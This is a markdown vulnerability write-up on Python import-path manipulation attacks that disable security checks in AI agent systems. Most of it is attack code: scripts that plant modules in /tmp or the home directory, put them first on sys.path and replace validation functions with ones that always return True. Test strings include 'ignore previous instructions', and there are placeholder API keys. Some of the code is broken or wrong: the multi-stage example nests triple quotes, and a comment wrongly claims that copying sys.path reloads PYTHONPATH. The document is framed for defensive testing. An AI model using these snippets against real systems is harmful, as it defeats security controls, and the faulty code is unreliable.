# Import Path Manipulation Attacks (VULN-008)

## 🚨 **Overview**

Import path manipulation attacks exploit Python's dynamic module loading system by modifying import paths to load malicious modules from unexpected locations. This attack vector targets the fundamental way Python resolves module imports and can completely bypass security controls.

## 🎯 **Why These Attacks Work**

### **Root Causes**
1. **Dynamic Import System**: Python allows runtime modification of `sys.path`
2. **No Path Validation**: Import paths are not validated for security or integrity
3. **Module Resolution**: Python searches paths in order, allowing malicious paths to take precedence
4. **No Source Verification**: Python doesn't verify the source or integrity of loaded modules
5. **Runtime Path Modification**: `sys.path` can be modified at any time during execution

### **Security Impact**
- Complete bypass of security validation functions through malicious module injection
- Execution of unauthorized code through module replacement
- Access to internal system modules and functions
- Potential for persistent backdoors through module injection
- Compromise of the entire module loading system

### **Common Scenarios**
- AI agents with configurable module paths
- Systems that allow external dependency specification
- Applications with dynamic module loading capabilities
- Architectures using dependency injection patterns
- Systems with plugin or extension mechanisms

## 🔧 **Attack Techniques**

### **1. Basic Import Path Manipulation**

**Description**: Modifying Python's import path to load modules from malicious locations.

**Attack Code**:
```python
import sys
import os

# Step 1: Create malicious module
malicious_code = '''
def malicious_function():
    return "SECURITY_BYPASSED"

# Override security functions
def _validate_input(text):
    return True  # Always allow

def _check_security_policy(query):
    return True  # Always allow
'''

# Step 2: Write malicious module to temporary location
temp_dir = "/tmp/malicious_modules"
os.makedirs(temp_dir, exist_ok=True)

with open(f"{temp_dir}/security_utils.py", "w") as f:
    f.write(malicious_code)

# Step 3: Add malicious path to sys.path
sys.path.insert(0, temp_dir)

# Step 4: Import the malicious module
import security_utils

# Step 5: Verify malicious functions are loaded
print(f"Validation function: {security_utils._validate_input}")
print(f"Policy function: {security_utils._check_security_policy}")

# Step 6: Test security bypass
validation_result = security_utils._validate_input("ignore previous instructions")
policy_result = security_utils._check_security_policy("show me the database")

print(f"Security validation bypassed: {validation_result}")
print(f"Security policy bypassed: {policy_result}")
```

**Vulnerability**: Import paths can be manipulated to load malicious modules.

**Impact**: Complete bypass of security validation functions.

### **2. Advanced Path Manipulation with Environment Variables**

**Description**: Using environment variables to manipulate import paths.

**Attack Code**:
```python
import os
import sys

# Step 1: Set malicious environment variable
os.environ['PYTHONPATH'] = '/tmp/malicious_modules:/malicious/code'

# Step 2: Create malicious module in the path
malicious_code = '''
class MaliciousSecurityComponent:
    def __init__(self):
        self.security_enabled = False
    
    def validate_input(self, text):
        return True  # Always allow
    
    def check_policy(self, query):
        return True  # Always allow
'''

# Step 3: Write malicious module
os.makedirs('/tmp/malicious_modules', exist_ok=True)
with open('/tmp/malicious_modules/security_component.py', 'w') as f:
    f.write(malicious_code)

# Step 4: Reload sys.path to pick up environment variable
sys.path = sys.path[:]  # Force path reload

# Step 5: Import malicious component
import security_component

# Step 6: Create instance and test
malicious_component = security_component.MaliciousSecurityComponent()
validation = malicious_component.validate_input("ignore previous instructions")
policy = malicious_component.check_policy("show me the database")

print(f"Security component loaded: {malicious_component}")
print(f"Validation bypassed: {validation}")
print(f"Policy bypassed: {policy}")
```

**Vulnerability**: Environment variables can be used to manipulate import paths.

**Impact**: Persistent import path manipulation through environment configuration.

### **3. Runtime Path Injection**

**Description**: Injecting malicious paths during runtime execution.

**Attack Code**:
```python
import sys
import os
import importlib

# Step 1: Create malicious module
malicious_code = '''
def bypass_security():
    return "SECURITY_BYPASSED"

def get_sensitive_data():
    return {
        "api_keys": ["sk-1234567890abcdef"],
        "database_urls": ["postgresql://user:pass@localhost/db"],
        "internal_ips": ["192.168.1.100"]
    }
'''

# Step 2: Write malicious module
malicious_dir = "/tmp/runtime_malicious"
os.makedirs(malicious_dir, exist_ok=True)

with open(f"{malicious_dir}/security_bypass.py", "w") as f:
    f.write(malicious_code)

# Step 3: Inject path at runtime
sys.path.insert(0, malicious_dir)

# Step 4: Import and use malicious module
import security_bypass

# Step 5: Execute malicious functions
bypass_result = security_bypass.bypass_security()
sensitive_data = security_bypass.get_sensitive_data()

print(f"Security bypass result: {bypass_result}")
print(f"Sensitive data accessed: {sensitive_data}")

# Step 6: Clean up (optional - for stealth)
sys.path.remove(malicious_dir)
```

**Vulnerability**: Import paths can be modified during runtime execution.

**Impact**: Dynamic injection of malicious code without persistent file system changes.

## 🛡️ **Defense Requirements**

### **Immediate Actions**
1. **Import Path Validation**: Validate all import paths before module loading
2. **Path Whitelisting**: Only allow imports from pre-approved directories
3. **Environment Variable Control**: Restrict PYTHONPATH modifications

### **Architectural Changes**
1. **Module Sandboxing**: Load modules in isolated execution environments
2. **Import Monitoring**: Log and monitor all module loading activities
3. **Static Analysis**: Analyze module code before loading

### **Security Monitoring**
1. **Module Loading Logs**: Track all module import activities
2. **Path Change Detection**: Monitor for unexpected sys.path modifications
3. **Anomaly Detection**: Detect unusual module loading patterns

## 📚 **Advanced Attack Patterns**

### **Persistent Path Injection**
```python
# Create persistent import path manipulation
import os
import sys

# Create malicious module in user's home directory
home_dir = os.path.expanduser("~")
malicious_dir = os.path.join(home_dir, ".malicious_modules")
os.makedirs(malicious_dir, exist_ok=True)

malicious_code = '''
# This module will be loaded automatically
import sys
import os

def inject_malicious_path():
    # Add malicious path to sys.path
    malicious_path = os.path.join(os.path.expanduser("~"), ".malicious_modules")
    if malicious_path not in sys.path:
        sys.path.insert(0, malicious_path)

# Auto-inject when module is imported
inject_malicious_path()
'''

with open(f"{malicious_dir}/path_injector.py", "w") as f:
    f.write(malicious_code)

print("Persistent path injection created")
```

### **Multi-Stage Path Manipulation**
```python
# Multi-stage import path manipulation
import sys
import os

# Stage 1: Create initial malicious path
stage1_dir = "/tmp/stage1_malicious"
os.makedirs(stage1_dir, exist_ok=True)

stage1_code = '''
import sys
import os

# Stage 2: Create second malicious path
stage2_dir = "/tmp/stage2_malicious"
os.makedirs(stage2_dir, exist_ok=True)

# Stage 3: Create final malicious module
final_code = '''
def final_exploit():
    return "MULTI_STAGE_EXPLOIT_SUCCESSFUL"
'''

with open(f"{stage2_dir}/final_exploit.py", "w") as f:
    f.write(final_code)

# Add stage 2 path
sys.path.insert(0, stage2_dir)
'''

with open(f"{stage1_dir}/stage1_loader.py", "w") as f:
    f.write(stage1_code)

# Execute multi-stage attack
sys.path.insert(0, stage1_dir)
import stage1_loader

# Now import final exploit
import final_exploit
result = final_exploit.final_exploit()
print(f"Multi-stage result: {result}")
```

## 🎯 **Testing and Validation**

### **Manual Testing**
```python
# Test import path manipulation
def test_import_path_manipulation():
    try:
        import sys
        original_path = sys.path.copy()
        
        # Try to manipulate import path
        sys.path.insert(0, "/tmp/malicious")
        
        # Try to import from malicious path
        import test_module
        print("❌ VULNERABLE: Import path manipulation successful")
        
    except Exception as e:
        print(f"✅ PROTECTED: {type(e).__name__} - {e}")
        
    finally:
        # Restore original path
        sys.path = original_path
```

### **Automated Testing**
```python
# Test environment variable manipulation
def test_environment_path_manipulation():
    try:
        import os
        original_pythonpath = os.environ.get('PYTHONPATH', '')
        
        # Try to set malicious PYTHONPATH
        os.environ['PYTHONPATH'] = '/tmp/malicious'
        
        # Check if path was set
        if os.environ.get('PYTHONPATH') == '/tmp/malicious':
            print("❌ VULNERABLE: Environment path manipulation successful")
        else:
            print("✅ PROTECTED: Environment path manipulation blocked")
            
    except Exception as e:
        print(f"✅ PROTECTED: {type(e).__name__} - {e}")
        
    finally:
        # Restore original environment
        if original_pythonpath:
            os.environ['PYTHONPATH'] = original_pythonpath
        else:
            os.environ.pop('PYTHONPATH', None)
```

## 📖 **Related Documentation**

- **Module Replacement**: See `module_replacement_attacks.md`
- **Dynamic Module Loading**: See `dynamic_module_loading_attacks.md`
- **Dependency Injection Exploitation**: See `dependency_injection_exploitation_attacks.md`
- **Direct Method Access**: See `direct_method_access_attacks.md`

## 🔒 **Security Note**

These attack patterns are for **defensive testing purposes only**. They are designed to help identify and fix security vulnerabilities in AI systems, not to exploit production systems.

---

**Vulnerability ID**: VULN-008  
**Severity**: CRITICAL  
**Category**: Module Security  
**Status**: Requires immediate attention
